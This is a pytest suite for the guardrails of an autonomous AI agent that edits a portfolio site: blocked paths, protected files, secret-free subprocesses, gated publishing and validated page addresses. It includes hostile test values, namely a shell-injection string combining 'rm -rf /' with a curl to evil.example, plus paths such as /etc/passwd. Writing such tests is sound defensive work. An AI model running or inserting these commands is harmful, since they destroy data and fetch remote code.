"""Guardrails of the autonomous agent. No network and no model calls."""

import base64
import json
import re
import subprocess
import sys
import time
from pathlib import Path

import pytest

from scripts import portfolio_agent as agent


@pytest.mark.parametrize(
    "path",
    ["../outside.txt", "/etc/passwd", "C:/Windows/win.ini", "a\\b.txt", "", ".git/config", ".env", ".env.local",
     "config/.env.production", "docs/../../x"],
)
def test_paths_that_can_never_be_read(path):
    with pytest.raises(ValueError):
        agent.safe_relative(path, writing=False)


@pytest.mark.parametrize(
    "path",
    [".github/workflows/agent.yml", ".github/agent-brief.md", ".githooks/pre-push", "analytics/collector.gs",
     "analytics/catalog.json", "scripts/portfolio_agent.py", "scripts/page_probe.cjs"],
)
def test_guardrails_are_readable_but_not_writable(path):
    assert agent.safe_relative(path, writing=False) == path
    with pytest.raises(ValueError):
        agent.safe_relative(path, writing=True)


def test_ordinary_files_are_writable():
    assert agent.safe_relative("templates/home.html", writing=True) == "templates/home.html"
    assert agent.safe_relative("scripts/build_cv.py", writing=True) == "scripts/build_cv.py"
    assert agent.safe_relative("content/./ui.json", writing=True) == "content/ui.json"


def test_checks_before_publishing_cover_what_ci_runs_before_the_merge():
    workflow = (agent.ROOT / ".github" / "workflows" / "validate.yml").read_text(encoding="utf-8")
    checks = [" ".join(command) for command in agent.PORTFOLIO_CHECKS]
    # The same files are linted, so a file added to CI cannot be forgotten here.
    linted = re.search(r"uv run (ruff check .+)", workflow).group(1).split()
    assert "uv run " + " ".join(linted) in checks
    for command in ("npm run test:syntax", "npm test"):
        assert command in checks and f"run: {command}" in workflow
    # The browser suite is the one CI runs, started after the quick checks have built the site
    # it tests. Its extra options only make it give up sooner; none of them selects tests.
    assert "uv run python build_site.py" in checks and "run: npm run test:browser" in workflow
    assert agent.BROWSER_CHECK[:4] == ("npm", "run", "test:browser", "--")
    assert all(re.fullmatch(r"--(max-failures|global-timeout)=\d+", option) for option in agent.BROWSER_CHECK[4:])
    # One answer never outlasts the prompt cache, which lives five minutes from the start of a request.
    assert agent.CHECK_WAIT <= 200


def test_checks_verdict():
    done = {"status": "completed", "conclusion": "success"}
    assert agent.checks_verdict([]) == "none"
    assert agent.checks_verdict([done, {"status": "in_progress", "conclusion": None}]) == "pending"
    assert agent.checks_verdict([done, {"status": "completed", "conclusion": "skipped"}]) == "green"
    assert agent.checks_verdict([done, {"status": "completed", "conclusion": "failure"}]) == "red"
    assert agent.checks_verdict([done, {"status": "completed", "conclusion": "cancelled"}]) == "red"


def test_dependabot_merges_are_limited_to_manifests_and_lockfiles():
    assert agent.only_dependency_files(["uv.lock"])
    assert agent.only_dependency_files(["package.json", "package-lock.json", "tools/pyproject.toml"])
    assert not agent.only_dependency_files([])
    assert not agent.only_dependency_files(["uv.lock", ".github/workflows/validate.yml"])
    assert not agent.only_dependency_files(["package.json", "scripts/postinstall.js"])


class DependabotGitHub:
    dry_run = False

    def __init__(self, files, runs, mergeable=True):
        self.files, self.runs, self.mergeable, self.merged = files, runs, mergeable, []

    def dependency_pulls(self, _):
        return [{"number": 7, "head": {"sha": "abc"}}]

    def call(self, *_, **__):
        return [{"filename": name} for name in self.files]

    def verdict(self, *_):
        return agent.checks_verdict(self.runs)

    def write(self, method, path, **_):
        if not self.mergeable:
            raise RuntimeError("405")
        self.merged.append(path)


def test_dependabot_pull_requests_merge_only_when_safe_and_green():
    green = [{"status": "completed", "conclusion": "success"}]
    red = [{"status": "completed", "conclusion": "failure"}]
    ok = DependabotGitHub(["uv.lock"], green)
    assert agent.settle_dependency_pulls(ok, "o/r") == {7: "merged"} and ok.merged
    for gh in (DependabotGitHub(["uv.lock"], red), DependabotGitHub(["uv.lock"], []),
               DependabotGitHub(["uv.lock", "setup.py"], green), DependabotGitHub(["uv.lock"], green, False)):
        assert agent.settle_dependency_pulls(gh, "o/r")[7].startswith("left") and not gh.merged


def test_project_repos_only_lists_the_owners_public_repositories():
    repos = agent.project_repos("joaosnet")
    assert repos and all(repo.startswith("joaosnet/") for repo in repos)
    assert len(repos) == len(set(repos))


def test_rotation_gives_every_project_a_turn_and_the_most_visited_two():
    projects = {"o/a": "a", "o/b": "b", "o/c": "c", "o/d": "d"}
    assert agent.rotation(projects, {}) == ["o/a", "o/b", "o/c", "o/d"]
    cycle = agent.rotation(projects, {"c": 9, "a": 4, "d": 1, "zzz": 50})
    assert sorted(set(cycle)) == sorted(projects)
    assert cycle.count("o/c") == 2 and cycle.count("o/a") == 2 and cycle.count("o/b") == 1
    assert all(cycle[i] != cycle[i - 1] for i in range(1, len(cycle)))


def test_diary_entry_reports_outcomes_and_telemetry_and_mentions_the_owner():
    telemetry = {"available": True, "events": 40, "days": 30, "name": {"page_view": 12},
                 "element": {"gate-recruiter": 3, "exit-no": 2}, "previous": {"events": 25}}
    entry = agent.diary_entry("joaosnet", {"o/r": "completed"}, {"o/r": "Abri o PR #5."}, telemetry,
                              {"output_tokens": 10}, "https://example.test/run", False)
    assert entry.startswith("@joaosnet ")
    assert "Abri o PR #5." in entry and "### o/r" in entry
    assert "40 eventos em 30 dias (período anterior: 25)" in entry
    assert "recrutando 3" in entry and "não 2" in entry
    offline = agent.diary_entry("joaosnet", {}, {}, {"available": False, "reason": "sem chave"}, {}, "", True)
    assert "dry-run" in offline and "Telemetria indisponível: sem chave" in offline


def test_diary_is_only_logged_in_dry_run(monkeypatch, capsys):
    monkeypatch.setenv("DIARY_TOKEN", "unused")
    monkeypatch.setattr(agent.requests, "Session", lambda: pytest.fail("no network in dry-run"))
    agent.post_diary("o/r", "corpo do diário", dry_run=True)
    assert "corpo do diário" in capsys.readouterr().out


def test_owner_decisions_extend_the_instructions_only_when_set(monkeypatch, tmp_path):
    monkeypatch.delenv("AGENT_OWNER_NOTES", raising=False)
    monkeypatch.setattr(agent, "BRIEF", tmp_path / "missing.md")
    assert agent.system_prompt() == agent.SYSTEM
    # The public brief first: the model may cite it.
    brief = tmp_path / "brief.md"
    brief.write_text("Keep the dark theme.\n", encoding="utf-8")
    monkeypatch.setattr(agent, "BRIEF", brief)
    public = agent.system_prompt()
    assert public.startswith(agent.SYSTEM) and "Keep the dark theme." in public and "you may cite it" in public
    # Then the private notes, which it must never repeat.
    monkeypatch.setenv("AGENT_OWNER_NOTES", "Leave the changelog alone.")
    prompt = agent.system_prompt()
    assert prompt.startswith(public) and "Leave the changelog alone." in prompt
    assert "never quote" in prompt


def test_the_brief_in_the_repository_reaches_the_model_whole_and_holds_no_contact_data(monkeypatch):
    monkeypatch.delenv("AGENT_OWNER_NOTES", raising=False)
    brief = agent.BRIEF.read_text(encoding="utf-8").strip()
    assert 200 < len(brief) <= 6000
    assert agent.system_prompt().endswith(brief + "\n")
    # The file is public: decisions only, no e-mail address and no phone number.
    assert not re.search(r"[\w.+-]+@[\w-]+\.\w+|\+?\d[\d ().-]{8,}\d", brief)


@pytest.mark.parametrize("path", ["/", "/en/", "/projects/dmovel/", "/services/?from=hero#rates", "/a_b-c.d/~x"])
def test_page_addresses_inside_the_site_are_accepted(path):
    assert agent.site_path(path) == path


@pytest.mark.parametrize(
    "path",
    ["", "en/", "//evil.example/", "http://evil.example/", "/../secret", "/a/../../secret", "/.git/config", "/.env",
     "/%2e%2e/secret", "/%2Egit/config", "/a\\b", "/a b", "/%00", "/%zz", "/" + "a" * 300, None, 7],
)
def test_page_addresses_that_leave_the_site_are_refused(path):
    with pytest.raises(ValueError):
        agent.site_path(path)


def test_picture_cost_follows_the_patches_the_api_counts():
    assert agent.picture_tokens(1440, 900) == agent.SCREEN_TOKENS == 52 * 33
    assert agent.picture_tokens(780, 1688) <= agent.SCREEN_TOKENS
    assert agent.picture_tokens(2576, 1456) == agent.SHEET_TOKENS == 92 * 52
    assert agent.picture_tokens(6000, 6000) == agent.SHEET_TOKENS
    # A run can take the opening look (two screens, two whole pages) and still compare
    # several screens before and after a change.
    opening = 2 * agent.SCREEN_TOKENS + 2 * agent.SHEET_TOKENS
    assert (agent.VIEW_TOKEN_BUDGET - opening) // agent.SCREEN_TOKENS >= 12


def test_probe_gets_every_value_as_its_own_argument_and_failures_are_explained(monkeypatch, tmp_path):
    calls = []

    def answering(stdout, code=0, stderr=""):
        def run(command, cwd, timeout):
            calls.append((command, cwd))
            return subprocess.CompletedProcess(command, code, stdout=stdout, stderr=stderr)
        return run

    monkeypatch.setattr(agent, "run_fixed", answering('a warning line\n{"ok": true, "mode": "measure"}\n'))
    hostile = "click:#a; rm -rf / && $(curl evil.example)"
    answer = agent.run_probe(tmp_path, "measure", "/en/", "mobile", "light", actions=["key:Escape", hostile],
                             prefix="repo")
    assert answer == {"ok": True, "mode": "measure"}
    command, cwd = calls[0]
    assert command[:2] == ["node", str(agent.PROBE)] and cwd == agent.ROOT
    assert command[command.index("--root") + 1] == str(tmp_path)
    assert command[command.index("--path") + 1] == "/en/"
    assert command[command.index("--prefix") + 1] == "repo"
    assert [command[i + 1] for i, item in enumerate(command) if item == "--action"] == ["key:Escape", hostile]
    assert "--scroll" not in command and "--out" not in command

    refusal = '{"ok": false, "error": "there is no page at /x in the site"}'
    monkeypatch.setattr(agent, "run_fixed", answering(refusal, 1))
    with pytest.raises(RuntimeError, match="there is no page at /x"):
        agent.run_probe(tmp_path, "screen", "/x", "desktop", "dark", picture=tmp_path / "x.jpg")
    assert calls[-1][0][calls[-1][0].index("--out") + 1] == str(tmp_path / "x.jpg")

    monkeypatch.setattr(agent, "run_fixed", answering("", 3, "node: cannot find module"))
    with pytest.raises(RuntimeError, match="gave no answer.*exit code 3.*cannot find module"):
        agent.run_probe(tmp_path, "measure", "/", "desktop", "dark")


def test_subprocess_environment_has_no_credentials(monkeypatch):
    for name in agent.SECRET_ENV:
        monkeypatch.setenv(name, "secret")
    assert not set(agent.SECRET_ENV) & set(agent.clean_env())


def test_telemetry_degrades_without_a_key(monkeypatch):
    monkeypatch.delenv("REPORT_KEY", raising=False)
    assert agent.fetch_telemetry()["available"] is False


class FakeGitHub:
    token, login, dry_run = "unused", "agent-user", True

    def repo(self, _):
        return {"default_branch": "main"}

    def ensure_label(self, _):
        pass

    def write(self, *_, **__):
        return {"number": 0}


@pytest.fixture
def workspace(tmp_path, monkeypatch):
    """The portfolio's workspace over a local repository: no network."""
    pytest.importorskip("anthropic")
    origin = tmp_path / "origin"
    origin.mkdir()
    (origin / "README.md").write_text("hello world\n", encoding="utf-8")
    (origin / ".github").mkdir()
    (origin / ".github" / "ci.yml").write_text("on: push\n", encoding="utf-8")
    for command in (["init", "-q", "-b", "main"], ["add", "-A"],
                    ["-c", "user.name=t", "-c", "user.email=t@example.test", "commit", "-q", "-m", "init"]):
        subprocess.run(["git", *command], cwd=origin, check=True)

    real_git = agent.Workspace.git

    def local_clone(self, *args, **kwargs):
        if args[0] == "clone":
            args = ("clone", "--quiet", str(origin), ".")
        return real_git(self, *args, **{**kwargs, "auth": False})

    monkeypatch.setattr(agent.Workspace, "git", local_clone)
    clone = tmp_path / "clone"
    clone.mkdir()
    return agent.Workspace(FakeGitHub(), "joaosnet/joaosnet.github.io", "joaosnet", True, clone)


def test_tools_edit_a_clone_and_refuse_protected_or_unchecked_changes(workspace):
    tools = {tool.name: tool for tool in workspace.tools()}
    assert set(tools) >= {"read_file", "replace_in_file", "run_checks", "create_issue", "publish_changes"}
    assert tools["publish_changes"].to_dict()["input_schema"]["required"] == ["title", "body"]

    assert "hello world" in tools["read_file"].call({"path": "README.md"})
    assert tools["read_file"].call({"path": ".git/config"}).startswith("ERROR")
    assert tools["write_file"].call({"path": ".github/ci.yml", "content": "x"}).startswith("ERROR")
    assert tools["replace_in_file"].call(
        {"path": "README.md", "old_text": "hello", "new_text": "olá"}
    ) == "edited README.md"
    # The portfolio requires green checks after the last edit.
    assert "run_checks must pass" in tools["publish_changes"].call({"title": "t", "body": "b"})
    workspace.checks_passed = True
    assert tools["publish_changes"].call({"title": "t", "body": "b"}).startswith("dry-run")
    assert "already published" in tools["publish_changes"].call({"title": "t", "body": "b"})


def python(code):
    """A stand-in for a check: a real process, because the checks are started, waited for and stopped."""
    return (sys.executable, "-c", code)


def test_checks_answer_while_the_browser_tests_run_and_again_with_their_verdict(workspace, monkeypatch):
    tools = {tool.name: tool for tool in workspace.tools()}
    monkeypatch.setattr(agent, "PORTFOLIO_CHECKS", (python("print('quick')"),))
    monkeypatch.setattr(agent, "BROWSER_CHECK", python("import time; time.sleep(2.5); print('2 passed')"))
    monkeypatch.setattr(agent, "CHECK_WAIT", 0.2)
    workspace.touched()

    answers = [tools["run_checks"].call({})]
    assert "still running" in answers[0] and "Call run_checks again" in answers[0]
    # The quick checks have built the site: a look at a page must not rebuild it under the suite.
    assert workspace.site_built and not workspace.checks_passed
    assert "still running" in tools["publish_changes"].call({"title": "t", "body": "b"})
    while "still running" in answers[-1] and len(answers) < 30:
        answers.append(tools["run_checks"].call({}))
    # It kept answering instead of keeping the model waiting, and the last answer is the verdict.
    assert len(answers) > 1 and answers[-1] == "All checks passed."
    assert workspace.checks_passed and workspace.browser_check is None
    assert tools["publish_changes"].call({"title": "t", "body": "b"}).startswith("ERROR: there are no changes")


def test_failing_checks_are_reported_in_their_own_words(workspace, monkeypatch):
    tools = {tool.name: tool for tool in workspace.tools()}
    monkeypatch.setattr(agent, "BROWSER_CHECK", python("print('1 failed: hero overlaps'); raise SystemExit(1)"))
    monkeypatch.setattr(agent, "PORTFOLIO_CHECKS", (python("raise SystemExit('lint: unused import')"),))
    answer = tools["run_checks"].call({})
    # A quick check that fails ends the round: the browser suite is not started for nothing.
    assert answer.startswith("FAILED: ") and "lint: unused import" in answer and workspace.browser_check is None

    monkeypatch.setattr(agent, "PORTFOLIO_CHECKS", ())
    answer = tools["run_checks"].call({})
    assert answer.startswith("FAILED: ") and "1 failed: hero overlaps" in answer
    assert not workspace.checks_passed and workspace.browser_check is None
    assert "run_checks must pass" in tools["publish_changes"].call({"title": "t", "body": "b"})

    # A suite that never ends is stopped, and that is a failure too.
    monkeypatch.setattr(agent, "BROWSER_CHECK", python("import time; time.sleep(120)"))
    monkeypatch.setattr(agent, "CHECK_WAIT", 0.2)
    monkeypatch.setattr(agent, "BROWSER_CHECK_LIMIT", 0.5)
    assert "did not finish" in tools["run_checks"].call({})
    assert not workspace.checks_passed and workspace.browser_check is None


def test_an_edit_stops_the_browser_tests_and_whatever_they_started(workspace, monkeypatch, tmp_path):
    tools = {tool.name: tool for tool in workspace.tools()}
    beat = tmp_path / "heartbeat.txt"
    # The suite starts a web server and browsers. Here: a second process that keeps writing.
    writer = f"import time\nwhile True:\n    open({str(beat)!r}, 'a').write('x')\n    time.sleep(0.05)"
    starter = f"import subprocess, sys, time; subprocess.Popen([sys.executable, '-c', {writer!r}]); time.sleep(120)"
    monkeypatch.setattr(agent, "PORTFOLIO_CHECKS", ())
    monkeypatch.setattr(agent, "BROWSER_CHECK", python(starter))
    monkeypatch.setattr(agent, "CHECK_WAIT", 0.2)
    assert "still running" in tools["run_checks"].call({})
    suite = workspace.browser_check[0]
    waited = time.monotonic()
    while not beat.exists() and time.monotonic() - waited < 15:
        time.sleep(0.05)
    assert beat.exists()

    edit = {"path": "README.md", "old_text": "hello", "new_text": "olá"}
    assert tools["replace_in_file"].call(edit) == "edited README.md"
    assert workspace.browser_check is None and suite.poll() is not None
    assert not workspace.checks_passed and not workspace.site_built
    time.sleep(0.5)
    written = beat.stat().st_size
    time.sleep(0.5)
    assert beat.stat().st_size == written
    # The next round starts from the beginning, on the files as they are now.
    monkeypatch.setattr(agent, "BROWSER_CHECK", python("print('2 passed')"))
    assert tools["run_checks"].call({}) == "All checks passed."


def test_page_tools_return_a_picture_or_facts_within_the_budget_of_a_run(workspace, monkeypatch):
    tools = {tool.name: tool for tool in workspace.tools()}
    view, measure = tools["view_page"], tools["measure_page"]
    assert view.to_dict()["input_schema"]["properties"]["viewport"]["enum"] == ["desktop", "mobile"]
    asked = []

    def probe(root, mode, path, viewport, color_scheme, scroll_to="", actions=(), prefix="", picture=None):
        asked.append((root, mode, path, viewport, color_scheme, scroll_to, tuple(actions), prefix))
        if mode == "measure":
            return {"ok": True, "mode": mode, "page": {"height": 9000}, "filler": "x" * 50_000}
        Path(picture).write_bytes(b"jpeg bytes")
        width, height = (2576, 1456) if mode == "sheet" else (1440, 900)
        return {"ok": True, "mode": mode, "scroll_y": 0,
                "image": {"file": str(picture), "width": width, "height": height, "bytes": 10}}

    monkeypatch.setattr(agent, "run_probe", probe)
    monkeypatch.setattr(agent.Workspace, "site", lambda self: (self.dir / "dist", ""))

    facts, picture = view.call({"path": "/en/", "viewport": "mobile", "scroll_to": "#contact",
                                "actions": ["key:Escape"]})
    assert asked[-1] == (workspace.dir / "dist", "screen", "/en/", "mobile", "dark", "#contact", ("key:Escape",), "")
    assert picture["type"] == "image" and picture["source"]["media_type"] == "image/jpeg"
    assert base64.b64decode(picture["source"]["data"]) == b"jpeg bytes"
    facts = json.loads(facts["text"])
    # The runner's file path stays out of the conversation, and the model learns what is left.
    assert "image" not in facts and facts["scroll_y"] == 0
    left = agent.VIEW_TOKEN_BUDGET - agent.SCREEN_TOKENS
    assert workspace.view_tokens == left
    assert facts["pictures_left"] == {"screens": left // agent.SCREEN_TOKENS,
                                      "or_whole_pages": left // agent.SHEET_TOKENS}

    # A whole page has no scroll position and costs a sheet.
    view.call({"whole_page": True, "scroll_to": "900"})
    assert asked[-1][1] == "sheet" and asked[-1][5] == ""
    assert workspace.view_tokens == left - agent.SHEET_TOKENS

    # Addresses outside the site and unknown options never reach the probe.
    count = len(asked)
    assert view.call({"path": "//evil.example/"}).startswith("ERROR")
    assert measure.call({"path": "/.git/config"}).startswith("ERROR")
    # The SDK turns this into an error answer for the model instead of ending the run.
    with pytest.raises(ValueError, match="Invalid arguments"):
        view.call({"viewport": "tablet"})
    assert len(asked) == count

    # A probe failure is an answer for the model, and costs nothing.
    def broken(*_, **__):
        raise RuntimeError('scroll target "#nope" was not found')

    monkeypatch.setattr(agent, "run_probe", broken)
    assert view.call({"scroll_to": "#nope"}) == 'ERROR: scroll target "#nope" was not found'
    assert workspace.view_tokens == left - agent.SHEET_TOKENS
    monkeypatch.setattr(agent, "run_probe", probe)

    # Budgets: pictures by what they cost, measurements by count. Long answers are cut and say so.
    workspace.view_tokens = agent.SCREEN_TOKENS - 1
    assert "used up" in view.call({})
    text = measure.call({"viewport": "mobile"})
    assert text.startswith('{"measurements_left": %d,' % (agent.MAX_MEASURES_PER_RUN - 1))
    assert len(text) < agent.MAX_MEASURE_CHARS + 100 and text.endswith("more than fits)")
    workspace.measures = agent.MAX_MEASURES_PER_RUN
    assert "used up" in measure.call({})


def test_the_portfolio_is_built_before_it_is_looked_at_and_again_after_an_edit(workspace, monkeypatch):
    builds = []

    def build(command, cwd, timeout):
        builds.append((tuple(command), cwd))
        return subprocess.CompletedProcess(command, 0, stdout="", stderr="")

    monkeypatch.setattr(agent, "run_fixed", build)
    assert workspace.site() == (workspace.dir / "dist", "")
    workspace.site()
    assert builds == [(agent.SITE_BUILD, workspace.dir)]
    tools = {tool.name: tool for tool in workspace.tools()}
    assert tools["write_file"].call({"path": "templates/home.html", "content": "<h1>x</h1>"}).startswith("wrote")
    workspace.site()
    assert len(builds) == 2

    def failing(command, cwd, timeout):
        return subprocess.CompletedProcess(command, 1, stdout="jinja2.exceptions.TemplateSyntaxError", stderr="")

    monkeypatch.setattr(agent, "run_fixed", failing)
    workspace.touched()
    assert "does not build" in tools["view_page"].call({}) and "TemplateSyntaxError" in tools["measure_page"].call({})


def test_only_a_plain_static_page_of_a_project_can_be_looked_at(workspace):
    workspace.is_portfolio = False
    workspace.repo = "joaosnet/some-project"
    with pytest.raises(ValueError, match="no page to look at"):
        workspace.site()
    docs = workspace.dir / "docs"
    docs.mkdir()
    (docs / "index.html").write_text("<h1>docs</h1>", encoding="utf-8")
    # Served under the repository name, as GitHub Pages does for a project.
    assert workspace.site() == (docs.resolve(), "some-project")
    (workspace.dir / "index.html").write_text("<h1>home</h1>", encoding="utf-8")
    assert workspace.site() == (workspace.dir.resolve(), "some-project")
    # With a build step, the published page is not the file in the repository.
    (workspace.dir / "package.json").write_text('{"scripts": {"build": "vite build"}}', encoding="utf-8")
    assert workspace.site() == (docs.resolve(), "some-project")


def test_github_client_retries_idempotent_requests_on_dropped_connections(monkeypatch):
    monkeypatch.setattr(agent.GitHub, "call", lambda self, *_, **__: {"login": "agent-user"})
    retries = agent.GitHub("unused", dry_run=True).session.get_adapter("https://api.github.com").max_retries
    assert retries.total >= 3
    assert {"GET", "PUT", "DELETE"} <= set(retries.allowed_methods) and "POST" not in retries.allowed_methods
